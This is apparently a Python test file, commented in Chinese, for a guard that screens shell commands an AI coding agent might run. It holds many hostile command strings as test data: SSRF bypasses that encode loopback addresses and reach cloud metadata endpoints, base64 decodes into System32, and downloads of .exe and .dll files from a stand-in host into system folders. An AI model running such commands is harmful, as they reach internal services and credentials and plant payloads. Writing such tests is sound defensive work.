# -*- coding: utf-8 -*-
"""test_shell_fs_guard - 对抗检测第三源攻击式测试防线（2026-12-06 alpha 车道）。

双向覆盖：
  攻击面（必须拦截）：SSRF 规范化变体 ×13 / 解码落盘越界 ×3 / 下载器落盘越界 ×6
  误报防线（必须放行）：明文环回本机服务 / 公网域名 / 版本号噪声 / 项目内落盘 ×9
  撞车防线：run.py._ssrf_violation 联合判定（双闸对同一命令的分工语义不冲突）
"""
import os
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
_BACKEND = os.path.join(os.path.dirname(_HERE), 'tools', 'coding', 'backend')
_SERVER = os.path.join(os.path.dirname(_HERE), 'server')
for p in (_BACKEND, _SERVER):
    if p not in sys.path:
        sys.path.insert(0, p)

import _shell_fs_guard as sfg  # noqa: E402

CWD = os.path.dirname(_HERE)  # 项目根
_PASS = []
_FAIL = []


def _must_block(name, cmd, cwd=CWD):
    ok, reason, extras = sfg.check(cmd, cwd)
    if ok:
        _FAIL.append('[BLOCK-MISS] %s -> 放行了(应拦): %r' % (name, cmd[:90]))
    else:
        _PASS.append('block %s (%s)' % (name, (reason or '')[:60]))


def _must_allow(name, cmd, cwd=CWD):
    ok, reason, extras = sfg.check(cmd, cwd)
    if not ok:
        _FAIL.append('[FALSE-POS] %s -> 拦截了(应放): %r | %s' % (name, cmd[:90], (reason or '')[:90]))
    else:
        _PASS.append('allow %s' % name)


# ---------- C. SSRF 规范化对抗（必须拦） ----------
_must_block('C1 十进制整数环回', 'curl http://2130706433/api')
_must_block('C2 十六进制整数环回', 'curl http://0x7f000001/api')
_must_block('C3 八进制整数环回', 'curl http://017700000001/api')
_must_block('C4 八进制分段环回', 'curl http://0177.0.0.1:8630/api')
_must_block('C5 混合进制分段', 'curl http://0x7f.0.0.1/admin')
_must_block('C6 零填充环回', 'curl http://127.000.000.001:8630/api')
_must_block('C7 IPv6 环回缩写', 'curl http://[::1]:8630/api')
_must_block('C8 IPv6 全写环回', 'curl http://[0:0:0:0:0:0:0:1]/api')
_must_block('C9 IPv4-mapped 环回', 'curl http://[::ffff:127.0.0.1]/api')
_must_block('C10 明文私网 10/8', 'curl http://10.0.0.5/share')
_must_block('C11 明文私网 192.168', 'curl http://192.168.1.1/router')
_must_block('C12 明文私网 172.16', 'curl http://172.16.0.1/intranet')
_must_block('C13 云元数据裸段', 'curl http://169.254.169.254/latest/meta-data/')
_must_block('C14 GCP 元数据域名', 'curl https://metadata.google.internal/computeMetadata/v1/')
_must_block('C15 caret 藏匿变体', 'curl ^h^ttp://2130706433/api')
_must_block('C16 裸 token 八进制段', 'ping 0177.000.000.001')
_must_block('C17 IPv6 link-local', 'curl http://[fe80::1]/x')

# ---------- C-b. 误报防线（必须放行） ----------
_must_allow('A1 明文环回本机服务', 'curl http://127.0.0.1:8630/api/schedule?action=list')
_must_allow('A2 明文环回裸 IP', 'ping 127.0.0.1')
_must_allow('A3 公网域名', 'curl -s https://api.github.com/repos/x/y')
_must_allow('A4 公网普通域名', 'curl https://example.com/')
_must_allow('A5 公网裸 IP', 'ping 8.8.8.8')
_must_allow('A6 版本号四段噪声', 'echo mytool version 1.2.3.4 released')
_must_allow('A7 数学点分噪声', 'echo 999.1.1.1 is not an ip form we guard')
_must_allow('A8 环回英文域名', 'curl http://localhost:8630/api')

# ---------- A. 解码落盘（必须拦） ----------
_must_block('D1 certutil 解码进 System32',
            'certutil -decode C:\\tmp\\evil.b64 C:\\Windows\\System32\\x.dll')
_must_block('D2 base64 重定向越界',
            'echo aGVsbG8= | base64 -d > C:\\Users\\Administrator\\Desktop\\pwn.txt')
_must_block('D3 python b64decode 内嵌越界路径',
            'python -c "open(r\'C:\\Windows\\System32\\evil.py\',\'wb\').write(__import__(\'base64\').b64decode(\'x\'))"')
_must_block('D4 openssl base64 解码落 C 根',
            'openssl base64 -d -in e.b64 -out C:\\_pwn.dll')

# ---------- A-b. 误报防线 ----------
_must_allow('B1 解码到项目内相对路径', 'certutil -decode in.b64 tmp\\out.txt')
_must_allow('B2 base64 重定向项目内', 'echo aGVsbg== | base64 -d > tmp\\x.txt')

# ---------- B. 下载器落盘（必须拦） ----------
_must_block('E1 curl -o 盘符根', 'curl http://x.example/y.exe -o C:\\_pwn.exe')
_must_block('E2 curl -o 越界目录', 'curl -L https://x.example/f.zip -o C:\\Windows\\Temp\\f.zip')
_must_block('E3 wget -O POSIX 绝对路径', 'wget https://x.example/sh -O /Windows/System32/x.dll')
_must_block('E4 iwr OutFile 越界', 'Invoke-WebRequest http://x.example/f -OutFile C:\\Users\\x\\Desktop\\f.txt')
_must_block('E5 certutil urlcache -f', 'certutil -urlcache -split -f http://x.example/x.exe C:\\Windows\\x.exe')
_must_block('E6 curl 重定向越界', 'curl -s http://x.example/x.js > C:\\_inject.js')
_must_block('E7 bitsadmin transfer 落盘',
            'bitsadmin /transfer job1 http://x.example/x.exe C:\\Windows\\x.exe')

# ---------- B-b. 误报防线 ----------
_must_allow('F1 curl 下载到项目内 tmp', 'curl http://127.0.0.1:8630/api/x -o tmp\\resp.json')
_must_allow('F2 curl 公网到项目内', 'curl -sL https://x.example/f.json -o tmp\\f.json')
_must_allow('F3 curl 纯请求无落盘', 'curl -s https://api.github.com/rate_limit')
_must_allow('F4 pip 装包（非下载器正则）', 'python\\python.exe -m pip install requests -i https://pypi.org/simple')
_must_allow('F5 iwr 公网管道无落盘', 'Invoke-WebRequest http://x.example/api | Select-Object StatusCode')
_must_allow('F6 curl -o 相对路径项目内', 'curl -O https://x.example/rel.json')

# ---------- 分层语义（双闸分工不冲突） ----------
def _layer_check():
    """run.py._ssrf_violation 与本模块对同一命令的判定互补：本模块命中集是 run.py 盲区。"""
    import run as run_mod
    blind = [
        ('http://2130706433', 'curl http://2130706433/api'),
        ('http://0177.0.0.1', 'curl http://0177.0.0.1/api'),
        ('http://[::1]', 'curl http://[::1]:8630/api'),
    ]
    for name, cmd in blind:
        rv = run_mod._ssrf_violation(cmd)
        ok, reason, _ = sfg.check(cmd, CWD)
        if rv is None and ok is False:
            _PASS.append('layer %s: run.py盲区→本模块补拦' % name)
        elif rv is not None and ok is True:
            _FAIL.append('[LAYER-Wrong] %s: run.py拦了但本模块放行(应双拦或分工)' % name)
        elif rv is None and ok is True:
            _FAIL.append('[LAYER-MISS] %s: 双闸全放行——规范化绕过成立!' % name)
        else:
            _PASS.append('layer %s: 双闸均拦(冗余可接受)' % name)


if __name__ == '__main__':
    _layer_check()
    print('=' * 60)
    for f in _FAIL:
        print('FAIL', f)
    print('=' * 60)
    print('PASS=%d FAIL=%d' % (len(_PASS), len(_FAIL)))
    sys.exit(1 if _FAIL else 0)
